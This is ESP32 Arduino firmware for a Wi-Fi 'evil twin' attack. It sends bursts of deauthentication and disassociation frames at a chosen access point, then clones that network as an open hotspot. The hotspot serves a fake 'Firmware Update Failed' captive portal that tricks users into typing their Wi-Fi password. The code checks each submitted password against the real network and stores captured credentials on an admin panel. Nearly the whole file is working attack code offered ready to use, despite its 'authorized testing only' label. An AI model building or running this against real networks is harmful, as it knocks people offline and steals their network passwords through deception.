// ESP32 Evil Twin + Deauthentication + Captive Portal (Rebuilt)
// Copyright (C) 2026 cybermaksx — co-authored by Codistri (https://github.com/Codistri)
//
// SPDX-License-Identifier: GPL-3.0-or-later
//
// This program is free software: you can redistribute it and/or modify it under
// the terms of the GNU General Public License as published by the Free Software
// Foundation, either version 3 of the License, or (at your option) any later
// version. It is distributed WITHOUT ANY WARRANTY. See the LICENSE file for the
// full text, and NOTICE for the retained MIT notice of the original work by
// aadesh0706 (https://github.com/aadesh0706) that this rebuild is based on.
//
// For educational and authorized testing only.

#include <Arduino.h>
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include "esp_wifi.h"
#include <Preferences.h>
#include "secrets.h" // ADMIN_TOKEN, CONTROL_AP_SSID, CONTROL_AP_PASS (gitignored; copy from secrets.h.example)
Preferences prefs; // NVS flash: log + uptime survive reboots

String bytesToStr(const uint8_t* b, uint32_t size);
const int MAX_NETWORKS = 16;
const int MAC_LEN = 6;

typedef struct
{
  String ssid;
  uint8_t ch;
  uint8_t bssid[MAC_LEN];
} _Network;

const byte DNS_PORT = 53;
DNSServer dnsServer;
WebServer webServer(80);

// ADMIN_TOKEN is defined in secrets.h (kept out of version control).

// true when the request carries the admin token; callers decide what to send on failure
bool checkToken() {
  return webServer.hasArg("token") && webServer.arg("token") == ADMIN_TOKEN;
}

void denyToken() {
  webServer.send(401, "text/plain", "401: admin token required");
}

_Network _networks[MAX_NETWORKS];
_Network _selectedNetwork;

void clearArray() {
  for (int i = 0; i < MAX_NETWORKS; i++) {
    _Network _network;
    _networks[i] = _network;
  }
}

String _correct = "";
String _tryPassword = "";
String _log = ""; // captured password attempts, shown on /admin
String _logRaw = ""; // persisted entries, one per line: uptimeSec\tsid\tpassword
bool hotspot_active = false;
bool deauthing_active = false;
bool verifying = false;
bool verifyPending = false; // WiFi.begin() is issued from loop() once VERIFY_DELAY_MS has passed
uint32_t verifyStartMs = 0;
const uint32_t VERIFY_DELAY_MS = 1000; // settle time after WiFi.disconnect() before WiFi.begin()
const uint32_t VERIFY_TIMEOUT_MS = 30000; // resume deauth even if the victim's browser never reaches /result

uint32_t totalUptimeSec = 0; // powered-on seconds, accumulated across reboots
uint32_t bootMillis = 0;
unsigned long upNow = 0;
const uint32_t LOG_TTL_SEC = 24UL * 60 * 60; // entries live 24h of active uptime

uint32_t effNowSec() {
  return totalUptimeSec + (millis() - bootMillis) / 1000;
}

void saveUptime() {
  totalUptimeSec = effNowSec();
  bootMillis = millis();
  prefs.putULong("uptime", totalUptimeSec);
}

void saveLog() {
  if (_logRaw.length() == 0) {
    prefs.remove("log");
    return;
  }
  prefs.putBytes("log", _logRaw.c_str(), _logRaw.length());
}

void loadLog() {
  prefs.begin("etwin", false);
  totalUptimeSec = prefs.getULong("uptime", 0);
  bootMillis = millis();
  size_t len = prefs.getBytesLength("log");
  if (len) {
    char* buf = (char*)malloc(len + 1);
    if (buf) {
      prefs.getBytes("log", buf, len);
      buf[len] = '\0';
      _logRaw = String(buf);
      free(buf);
    }
  }
  purgeOldEntries();
  _log = logToHtml();
}

// drop entries older than 24h, returns how many were dropped
int purgeOldEntries() {
  uint32_t nowSec = effNowSec();
  String keep = "";
  int dropped = 0;
  int start = 0;
  while (true) {
    int end = _logRaw.indexOf('\n', start);
    if (end < 0) break;
    String line = _logRaw.substring(start, end);
    start = end + 1;
    int tab = line.indexOf('\t');
    if (tab <= 0) continue;
    uint32_t t = line.substring(0, tab).toInt();
    // keep entries newer than our clock (uptime counter regressed across a reboot)
    // as well as those still inside the TTL; only genuinely old ones are dropped
    if (nowSec < t || (nowSec - t) < LOG_TTL_SEC) keep += line + "\n";
    else dropped++;
  }
  if (dropped) _logRaw = keep;
  return dropped;
}

// escapes text that reaches the page from outside (SSIDs, passwords)
String htmlEscape(const String& s) {
  String out = "";
  for (unsigned int i = 0; i < s.length(); i++) {
    char c = s.charAt(i);
    if (c == '&') out += "&amp;";
    else if (c == '<') out += "&lt;";
    else if (c == '>') out += "&gt;";
    else if (c == '"') out += "&quot;";
    else if (c == '\'') out += "&#39;";
    else out += c;
  }
  return out;
}

// the log is tab and newline separated, so control characters are replaced before storing
String logField(const String& s) {
  String out = s;
  for (unsigned int i = 0; i < out.length(); i++) {
    if ((uint8_t)out.charAt(i) < 0x20) out.setCharAt(i, '?');
  }
  return out;
}

// WPA passphrases are 8-63 printable ASCII characters; anything else can never verify
bool isValidPassphrase(const String& s) {
  if (s.length() < 8 || s.length() > 63) return false;
  for (unsigned int i = 0; i < s.length(); i++) {
    uint8_t c = s.charAt(i);
    if (c < 0x20 || c > 0x7E) return false;
  }
  return true;
}

bool hasBssid(const uint8_t* b) {
  for (int i = 0; i < MAC_LEN; i++) {
    if (b[i] != 0) return true;
  }
  return false;
}

// true once a network has been picked (a zero BSSID means nothing is selected)
bool hasTarget() {
  return hasBssid(_selectedNetwork.bssid);
}

String logToHtml() {
  String out;
  out.reserve(_logRaw.length() * 4); // ~90B HTML overhead per ~30B log line
  uint32_t nowSec = effNowSec();
  int start = 0;
  while (true) {
    int end = _logRaw.indexOf('\n', start);
    if (end < 0) break;
    String line = _logRaw.substring(start, end);
    start = end + 1;
    int t1 = line.indexOf('\t');
    int t2 = line.indexOf('\t', t1 + 1);
    if (t1 <= 0 || t2 < 0) continue;
    uint32_t t = line.substring(0, t1).toInt();
    String ssid = line.substring(t1 + 1, t2);
    String pass = line.substring(t2 + 1);
    uint32_t age = (nowSec > t) ? (nowSec - t) : 0;
    out += "<tr><td><code>";
    out += htmlEscape(ssid);
    out += "</code></td><td><code>";
    out += htmlEscape(pass);
    out += "</code></td><td class=muted>";
    if (age < 60) {
      out += "just now";
    } else if (age < 3600) {
      out += age / 60;
      out += "m ago";
    } else {
      out += (age / 3600);
      out += "h ago";
    }
    out += "</td></tr>";
  }
  return out;
}

void logAttempt(const String& ssid, const String& pass) {
  _logRaw += String(effNowSec()) + "\t" + logField(ssid) + "\t" + logField(pass) + "\n";
  if (_logRaw.length() > 2500) { // cap NVS blob size, drop oldest lines
    int cut = _logRaw.indexOf('\n', _logRaw.length() - 2500);
    if (cut > 0) _logRaw = _logRaw.substring(cut + 1);
  }
  purgeOldEntries();
  _log = logToHtml();
  saveUptime(); // persist the clock first, so the stored uptime never lags behind this entry's timestamp across a reboot
  saveLog();
  Serial.println("[CAPTURED] " + ssid + " -> " + pass);
}

void handleClear() {
  if (!checkToken()) {
    denyToken();
    return;
  }
  
  _logRaw = "";
  _log = "";
  saveLog();
  webServer.sendHeader("Location", "/admin");
  webServer.send(303);
}

// Lure page copy (victim-facing). Generic wording, not tied to any real brand.
#define SUBTITLE "Access Point Rescue Mode"
#define TITLE "Firmware Update Failed"
#define BODY "Your router ran into a problem while installing the latest firmware update automatically.<br><br>To roll back to the previous firmware and update manually later, please confirm your network password."

// Static CSS for the victim-facing captive portal. On the ESP32 a const char[]
// already lives in flash (no PROGMEM needed) and is never copied into the heap.
static const char LURE_CSS[] = R"css(
*{box-sizing:border-box}
body{margin:0;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Helvetica,Arial,sans-serif;background:#eef1f5;color:#1f2937;line-height:1.5}
.wrap{max-width:420px;margin:0 auto;padding:24px 16px}
.card{background:#fff;border-radius:16px;box-shadow:0 10px 30px rgba(0,0,0,.08);overflow:hidden}
.bar{background:#0b5fff;color:#fff;padding:18px 20px;font-size:13px;letter-spacing:.06em;text-transform:uppercase}
.bar b{display:block;font-size:18px;letter-spacing:0;text-transform:none;margin-bottom:2px}
.pad{padding:22px 20px}
.icon{font-size:40px;line-height:1;margin-bottom:6px}
h1{font-size:20px;margin:0 0 12px}
p{margin:0 0 16px;color:#374151}
label{display:block;font-size:13px;font-weight:600;margin-bottom:6px}
input[type=password]{width:100%;padding:12px 14px;border:1px solid #cbd5e1;border-radius:10px;font-size:16px}
button{width:100%;margin-top:14px;padding:12px;border:0;border-radius:10px;background:#0b5fff;color:#fff;font-size:16px;font-weight:600;cursor:pointer}
button:active{background:#0848c4}
.foot{text-align:center;color:#9ca3af;font-size:12px;padding:0 20px 18px}
)css";

// Static CSS for the operator control panel (/admin). Dark, compact, responsive.
static const char PANEL_CSS[] = R"css(
*{box-sizing:border-box}
body{margin:0;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Helvetica,Arial,sans-serif;background:#0f172a;color:#e2e8f0;line-height:1.5}
.wrap{max-width:760px;margin:0 auto;padding:18px 14px}
h2{font-size:13px;text-transform:uppercase;letter-spacing:.06em;margin:22px 0 10px;color:#94a3b8}
.status{display:flex;gap:10px;flex-wrap:wrap}
.badge{padding:6px 12px;border-radius:999px;font-size:13px;font-weight:600}
.on{background:#16a34a;color:#fff}
.off{background:#334155;color:#cbd5e1}
.controls{display:flex;gap:10px;flex-wrap:wrap}
.controls form{margin:0}
.controls button{padding:10px 16px;border:0;border-radius:10px;font-size:14px;font-weight:600;cursor:pointer;background:#2563eb;color:#fff}
.controls button:disabled{opacity:.4;cursor:not-allowed;background:#334155}
table{width:100%;border-collapse:collapse;font-size:14px;background:#111827;border-radius:12px;overflow:hidden;margin-bottom:6px}
th,td{padding:10px 12px;text-align:left;border-bottom:1px solid #1f2937}
th{background:#1e293b;color:#94a3b8;font-weight:600}
tr:last-child td{border-bottom:0}
tr.sel{background:#14532d}
td button{padding:6px 12px;border:0;border-radius:8px;font-size:13px;cursor:pointer;background:#334155;color:#e2e8f0}
td button.picked{background:#16a34a;color:#fff}
code{background:#1f2937;padding:2px 6px;border-radius:6px;font-size:13px}
.ok{background:#064e3b;border:1px solid #16a34a;padding:12px 14px;border-radius:10px;margin:14px 0}
.muted{color:#64748b}
.danger{background:#b91c1c!important;color:#fff!important}
@media(max-width:520px){.hidecol{display:none}}
)css";

String indexPage() {
  String a = htmlEscape(String(_selectedNetwork.ssid));
  String h = "<!DOCTYPE html><html><head><meta charset=\"UTF-8\">"
             "<meta name=viewport content=\"width=device-width,initial-scale=1\"><title>";
  h += a;
  h += " :: ";
  h += TITLE;
  h += "</title><style>";
  h += LURE_CSS;
  h += "</style></head><body><div class=wrap><div class=card><div class=bar><b>";
  h += a;
  h += "</b>";
  h += SUBTITLE;
  h += "</div><div class=pad><div class=icon>&#9888;</div><h1>";
  h += TITLE;
  h += "</h1><p>";
  h += BODY;
  h += "</p><form action='/' method=post><label>WiFi password</label>"
       "<input type=password name='password' minlength='8' "
       "placeholder='Enter network password' required>"
       "<button type=submit>Verify &amp; continue</button></form></div>"
       "<div class=foot>&#169; All rights reserved.</div></div></div></body></html>";
  return h;
}

// token prompt shown when the operator panel on / is requested without a token
String tokenPage() {
  String h = "<!DOCTYPE html><html><head><meta charset=\"UTF-8\">"
             "<meta name=viewport content=\"width=device-width,initial-scale=1\">"
             "<title>Admin access</title><style>";
  h += PANEL_CSS;
  h += "</style></head><body><div class=wrap><h2>Admin access</h2>"
       "<form method='post' action='/' class=controls>"
       "<input type='password' name='token' placeholder='Admin token' required "
       "style='padding:10px 14px;border-radius:10px;border:1px solid #334155;"
       "background:#111827;color:#e2e8f0;font-size:14px'>"
       "<button type='submit'>Enter</button></form></div></body></html>";
  return h;
}

void setup() {
  Serial.begin(115200);
  WiFi.persistent(false);  // never store captured STA creds - otherwise the board tries to auto-connect to the victim AP after reboot
  WiFi.setAutoReconnect(false);
  WiFi.mode(WIFI_AP_STA);
  WiFi.disconnect();
  startControlAP();

  webServer.on("/", handleIndex);
  webServer.on("/result", handleResult);
  webServer.on("/admin", handleAdmin);
  webServer.on("/clear", handleClear); 
  webServer.onNotFound(handleIndex);
  webServer.begin();
  loadLog();
  performScan(); // so the admin page has networks right after boot
}

// control hotspot (CONTROL_AP_SSID from secrets.h): what the operator connects to
void startControlAP() {
  hotspot_active = false;
  verifyPending = false; // a check still waiting for its WiFi.begin() must not run against the control AP
  verifying = false;
  dnsServer.stop();
  WiFi.softAPdisconnect(true);
  WiFi.softAPConfig(IPAddress(192, 168, 4, 1), IPAddress(192, 168, 4, 1), IPAddress(255, 255, 255, 0));
  WiFi.softAP(CONTROL_AP_SSID, CONTROL_AP_PASS);
  dnsServer.start(DNS_PORT, "*", IPAddress(192, 168, 4, 1));
}

// evil twin: open AP with the target's SSID on the target's channel
void startEvilTwin() {
  hotspot_active = true;
  dnsServer.stop();
  WiFi.softAPdisconnect(true);
  WiFi.softAPConfig(IPAddress(192, 168, 4, 1), IPAddress(192, 168, 4, 1), IPAddress(255, 255, 255, 0));
  //evil twin must live on the victim's channel, otherwise deauth frames hit nothing
  WiFi.softAP(_selectedNetwork.ssid.c_str(), nullptr, (uint8_t)_selectedNetwork.ch);
  dnsServer.start(DNS_PORT, "*", IPAddress(192, 168, 4, 1));
}

void performScan() {
  int n = WiFi.scanNetworks();
  clearArray();
  if (n >= 0) {
    for (int i = 0; i < n && i < MAX_NETWORKS; ++i) {
      _Network network;
      network.ssid = WiFi.SSID(i);
      for (int j = 0; j < MAC_LEN; j++) {
        network.bssid[j] = WiFi.BSSID(i)[j];
      }
      network.ch = WiFi.channel(i);
      _networks[i] = network;
    }
  }
}

void handleResult() {
  verifying = false; // done checking (page loads 15s after submission), resume deauth if it was on
  if (WiFi.status() != WL_CONNECTED) {
    webServer.send(200, "text/html", "<html><head><script> setTimeout(function(){window.location.href = '/';}, 4000); </script><meta name='viewport' content='initial-scale=1.0, width=device-width'><body><center><h2><wrong style='text-shadow: 1px 1px black;color:red;font-size:60px;width:60px;height:60px'>&#8855;</wrong><br>Wrong Password</h2><p>Please, try again.</p></center></body> </html>");
    Serial.println("Wrong password tried!");
  } else {
    _correct = "Successfully got password for: " + htmlEscape(_selectedNetwork.ssid) + " Password: " + htmlEscape(_tryPassword);
    deauthing_active = false; // the board is now a client of the victim network, stop kicking it
    startControlAP();
    Serial.println("Good password was entered !");
    Serial.println("Successfully got password for: " + _selectedNetwork.ssid + " Password: " + _tryPassword);
  }
}


// Operator control panel skeleton. {placeholders} are filled in controlPage();
// a const char[] keeps it in flash, out of the heap. The meta refresh re-GETs
// /admin?token=... every 10s so captured credentials appear without a manual reload.
static const char PANEL_HEAD[] =
  "<!DOCTYPE html><html><head><meta charset=\"UTF-8\">"
  "<meta name=viewport content=\"width=device-width,initial-scale=1\">"
  "<meta http-equiv=\"refresh\" content=\"10; url=/admin?token={token}\">"
  "<title>Control Panel</title><style>{css}</style></head><body><div class=wrap>"
  "<h2>Status</h2><div class=status>"
  "<span class='badge {deauth_cls}'>Deauth &middot; {deauth_state}</span>"
  "<span class='badge {twin_cls}'>Evil Twin &middot; {twin_state}</span></div>"
  "<h2>Controls</h2><div class=controls>"
  "<form method='post' action='/?deauth={deauth}'><input type='hidden' name='token' value='{token}'>"
  "<button{disabled}>{deauth_button}</button></form>"
  "<form method='post' action='/?hotspot={hotspot}'><input type='hidden' name='token' value='{token}'>"
  "<button{disabled}>{hotspot_button}</button></form></div>"
  "<h2>Networks</h2>"
  "<table><tr><th>SSID</th><th class=hidecol>BSSID</th><th>Ch</th><th>Target</th></tr>";

// control panel, served on / (no evil twin) and /admin
String controlPage() {
  String html = PANEL_HEAD;
  html.reserve(sizeof(PANEL_HEAD) + sizeof(PANEL_CSS) + _correct.length() + _log.length() + 4850); // CSS + ~4500B (16x ~280B rows) + footer

  // fill the template before any SSID is appended, so SSID text is never read as a placeholder.
  // {css} is substituted first; its CSS braces never match the named placeholders below.
  html.replace("{css}", PANEL_CSS);
  html.replace("{deauth_state}", deauthing_active ? "ON" : "off");
  html.replace("{deauth_cls}", deauthing_active ? "on" : "off");
  html.replace("{twin_state}", hotspot_active ? "ON" : "off");
  html.replace("{twin_cls}", hotspot_active ? "on" : "off");
  html.replace("{deauth_button}", deauthing_active ? "Stop deauthing" : "Start deauthing");
  html.replace("{deauth}", deauthing_active ? "stop" : "start");
  html.replace("{hotspot_button}", hotspot_active ? "Stop Evil Twin" : "Start Evil Twin");
  html.replace("{hotspot}", hotspot_active ? "stop" : "start");
  html.replace("{disabled}", hasTarget() ? "" : " disabled");
  html.replace("{token}", ADMIN_TOKEN);

  String selectedBssid = bytesToStr(_selectedNetwork.bssid, MAC_LEN);

  for (int i = 0; i < MAX_NETWORKS; ++i) {
    if (_networks[i].ssid == "") {
      break;
    }
    String bssid = bytesToStr(_networks[i].bssid, MAC_LEN);
    bool picked = (bssid == selectedBssid);
    html += picked ? "<tr class=sel><td>" : "<tr><td>";
    html += htmlEscape(_networks[i].ssid);
    html += "</td><td class=hidecol><code>";
    html += bssid;
    html += "</code></td><td>";
    html += _networks[i].ch;
    html += "</td><td><form method='post' action='/?ap=";
    html += bssid;
    html += "'><input type='hidden' name='token' value='";
    html += ADMIN_TOKEN;
    html += "'>";

    if (picked) {
      html += "<button class=picked>Selected</button></form></td></tr>";
    } else {
      html += "<button>Select</button></form></td></tr>";
    }
  }

  html += "</table>";

  if (_correct != "") {
    html += "<div class=ok>";
    html += _correct;
    html += "</div>";
  }

  if (_log != "") {
    html += "<h2>Captured credentials</h2>"
            "<table><tr><th>SSID</th><th>Password</th><th>Age</th></tr>";
    html += _log;
    html += "</table><div class=controls><form method='post' action='/clear'>"
            "<input type='hidden' name='token' value='";
    html += ADMIN_TOKEN;
    html += "'><button class=danger>Delete log</button></form></div>";
  }

  html += "</div></body></html>";
  return html;
}

// handles ?ap=, ?deauth= and ?hotspot= from the panel; returns true when a hotspot toggle was requested
bool applyControlArgs() {
  if (webServer.hasArg("ap")) {
    for (int i = 0; i < MAX_NETWORKS; i++) {
      if (hasBssid(_networks[i].bssid) && bytesToStr(_networks[i].bssid, MAC_LEN) == webServer.arg("ap")) {
        _selectedNetwork = _networks[i];
      }
    }
  }

  if (webServer.hasArg("deauth")) {
    if (webServer.arg("deauth") == "start" && hasTarget()) {
      deauthing_active = true;
    } else if (webServer.arg("deauth") == "stop") {
      deauthing_active = false;
    }
  }

  if (webServer.hasArg("hotspot")) {
    if (webServer.arg("hotspot") == "start" && hasTarget()) {
      startEvilTwin();
    } else if (webServer.arg("hotspot") == "stop") {
      startControlAP();
    }
    return true;
  }

  return false;
}

void handleIndex() {
  // ap/deauth/hotspot are operator commands; without a token check a victim
  // could stop the attack from its own browser (POST /?hotspot=stop)
  if (webServer.hasArg("ap") || webServer.hasArg("deauth") || webServer.hasArg("hotspot")) {
    if (!checkToken()) {
      denyToken();
      return;
    }
    if (applyControlArgs()) {
      webServer.send(204);
      return;
    }
  }

  if (hotspot_active == false) {
    // no evil twin: / is the operator panel, so it needs the token just like /admin
    if (!checkToken()) {
      webServer.send(401, "text/html", tokenPage());
      return;
    }
    webServer.send(200, "text/html", controlPage());
    return;
  }

  if (webServer.hasArg("password")) {
    String pass = webServer.arg("password");
    if (!isValidPassphrase(pass)) {
      webServer.send(200, "text/html", "<html><body><center><h2>Password must be 8-63 printable characters.</h2><a href='/'>Back</a></center></body></html>");
      return;
    }
    _tryPassword = pass;
    logAttempt(_selectedNetwork.ssid, _tryPassword);
    verifying = true; // pause deauth bursts, otherwise we deauth our own checking connection
    verifyStartMs = millis();
    verifyPending = true; // WiFi.begin() follows from loop() once the disconnect has settled
    WiFi.disconnect();
    webServer.send(200, "text/html", "<!DOCTYPE html> <html><script> setTimeout(function(){window.location.href = '/result';}, 15000); </script></head><body><center><h2 style='font-size:7vw'>Verifying integrity, please wait...<br><progress value='10' max='100'>10%</progress></h2></center></body> </html>");
  } else {
    webServer.send(200, "text/html", indexPage());
  }
}

void handleAdmin() {
  if (!checkToken()) {
    denyToken();
    return;
  }

  if (applyControlArgs()) {
    webServer.send(204);
    return;
  }

  webServer.send(200, "text/html", controlPage());
}

String bytesToStr(const uint8_t* b, uint32_t size) {
  String str;
  const char ZERO = '0';
  const char DOUBLEPOINT = ':';
  for (uint32_t i = 0; i < size; i++) {
    if (b[i] < 0x10) str += ZERO;
    str += String(b[i], HEX);

    if (i < size - 1) str += DOUBLEPOINT;
  }
  return str;
}

unsigned long now = 0;
unsigned long deauth_now = 0;

uint8_t broadcast[MAC_LEN] = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
uint8_t wifi_channel = 1;

void loop() {
  dnsServer.processNextRequest();
  webServer.handleClient();

  // start the credential check once the disconnect has settled, see handleIndex()
  if (verifyPending && millis() - verifyStartMs >= VERIFY_DELAY_MS) {
    verifyPending = false;
    WiFi.begin(_selectedNetwork.ssid.c_str(), _tryPassword.c_str(), _selectedNetwork.ch, _selectedNetwork.bssid);
  }

  // /result normally clears this flag; clear it here too so a closed victim tab cannot pause deauth forever
  if (verifying && millis() - verifyStartMs >= VERIFY_TIMEOUT_MS) {
    verifying = false;
  }

  if (deauthing_active && hasTarget() && !verifying && millis() - deauth_now >= 100) {
        int channel = _selectedNetwork.ch;
        if (channel >= 1 && channel <= 13) {
            WiFi.setChannel(channel);
        }

    // Deauth frame: FF..FF (broadcast) <- AP's BSSID, reason code 1
    uint8_t deauthPacket[26] = {0xC0, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0x00, 0x00, 0x01, 0x00};

    memcpy(&deauthPacket[10], _selectedNetwork.bssid, MAC_LEN);
    memcpy(&deauthPacket[16], _selectedNetwork.bssid, MAC_LEN);
    deauthPacket[24] = 1;   // deauth reason
    deauthPacket[25] = 0;

    // Raw frames can only be sent in promiscuous mode
    esp_wifi_set_promiscuous(true);

    // Burst of deauth frames: clients see them on their channel and disconnect
    for (int i = 0; i < 5; i++) {
      esp_err_t r1 = esp_wifi_80211_tx(WIFI_IF_AP, deauthPacket, sizeof(deauthPacket), false);
      deauthPacket[0] = 0xA0; // disassociation works on some stubborn clients
      esp_err_t r2 = esp_wifi_80211_tx(WIFI_IF_AP, deauthPacket, sizeof(deauthPacket), false);
      deauthPacket[0] = 0xC0;
      if (r1 != ESP_OK || r2 != ESP_OK) {
        Serial.println("send err: " + String((int)r1) + "," + String((int)r2));
      }
    }

    deauth_now = millis();
  }

  if (millis() - upNow >= 900000) { // every 15 minutes: persist uptime, purge >24h entries
    upNow = millis();
    saveUptime();
    if (purgeOldEntries() > 0) {
      _log = logToHtml();
      saveLog();
    }
  }

  // a blocking scan would switch channels and stall the burst loop, so it waits until deauth is off
  if (millis() - now >= 15000 && !hotspot_active && !deauthing_active) {
    performScan();
    now = millis();
  }
}
